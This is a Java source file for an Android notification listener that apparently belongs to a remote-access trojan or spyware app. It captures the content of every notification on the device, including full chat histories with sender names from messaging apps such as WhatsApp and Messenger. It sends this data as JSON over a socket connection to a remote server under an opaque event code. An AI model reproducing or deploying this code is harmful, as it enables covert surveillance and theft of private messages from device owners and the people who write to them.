package com.remote.app;

import org.json.JSONException;
import org.json.JSONObject;

import android.app.Notification;
import android.os.Bundle;
import android.os.IBinder;
import android.os.Parcelable;
import android.content.Intent;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class NotificationListener extends NotificationListenerService {

    @Override
    public IBinder onBind(Intent intent) {
        return super.onBind(intent);
    }

    @Override
    public void onListenerConnected() {
        super.onListenerConnected();
        try {
            StatusBarNotification[] activeNotifications = getActiveNotifications();
            if (activeNotifications != null) {
                for (StatusBarNotification sbn : activeNotifications) {
                    processAndSendNotification(sbn);
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        processAndSendNotification(sbn);
    }

    private void processAndSendNotification(StatusBarNotification sbn) {
        try {
            if (sbn == null || sbn.getNotification() == null) return;

            String appName = sbn.getPackageName();
            if (appName == null) appName = "unknown";

            Bundle extras = sbn.getNotification().extras;
            String title = "";
            String content = "";
            String subText = "";

            if (extras != null) {
                CharSequence titleCs = extras.getCharSequence(Notification.EXTRA_TITLE);
                if (titleCs != null) title = titleCs.toString();

                CharSequence contentCs = extras.getCharSequence(Notification.EXTRA_TEXT);
                if (contentCs == null) {
                    contentCs = extras.getCharSequence(Notification.EXTRA_BIG_TEXT);
                }
                if (contentCs != null) content = contentCs.toString();

                CharSequence subCs = extras.getCharSequence(Notification.EXTRA_SUB_TEXT);
                if (subCs != null) subText = subCs.toString();

                // Extract full conversation messages from MessagingStyle (Facebook Messenger, WhatsApp, etc.)
                if (extras.containsKey("android.messages")) {
                    Parcelable[] msgArray = extras.getParcelableArray("android.messages");
                    if (msgArray != null && msgArray.length > 0) {
                        StringBuilder sb = new StringBuilder();
                        for (Parcelable p : msgArray) {
                            if (p instanceof Bundle) {
                                Bundle msgBundle = (Bundle) p;
                                CharSequence textCs = msgBundle.getCharSequence("text");
                                CharSequence senderCs = msgBundle.getCharSequence("sender");
                                if (textCs != null && textCs.length() > 0) {
                                    if (sb.length() > 0) sb.append("\n");
                                    if (senderCs != null && senderCs.length() > 0) {
                                        sb.append(senderCs).append(": ");
                                    }
                                    sb.append(textCs);
                                }
                            }
                        }
                        if (sb.length() > 0) {
                            content = sb.toString();
                        }
                    }
                }
            }

            long postTime = sbn.getPostTime();
            String uniqueKey = sbn.getKey();
            if (uniqueKey == null) uniqueKey = appName + "_" + postTime;

            JSONObject data = new JSONObject();
            data.put("appName", appName);
            data.put("title", title);
            data.put("content", content);
            data.put("subText", subText);
            data.put("postTime", postTime);
            data.put("key", uniqueKey);

            if (IOSocket.getInstance().getIoSocket() != null) {
                IOSocket.getInstance().getIoSocket().emit("0xNO", data);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
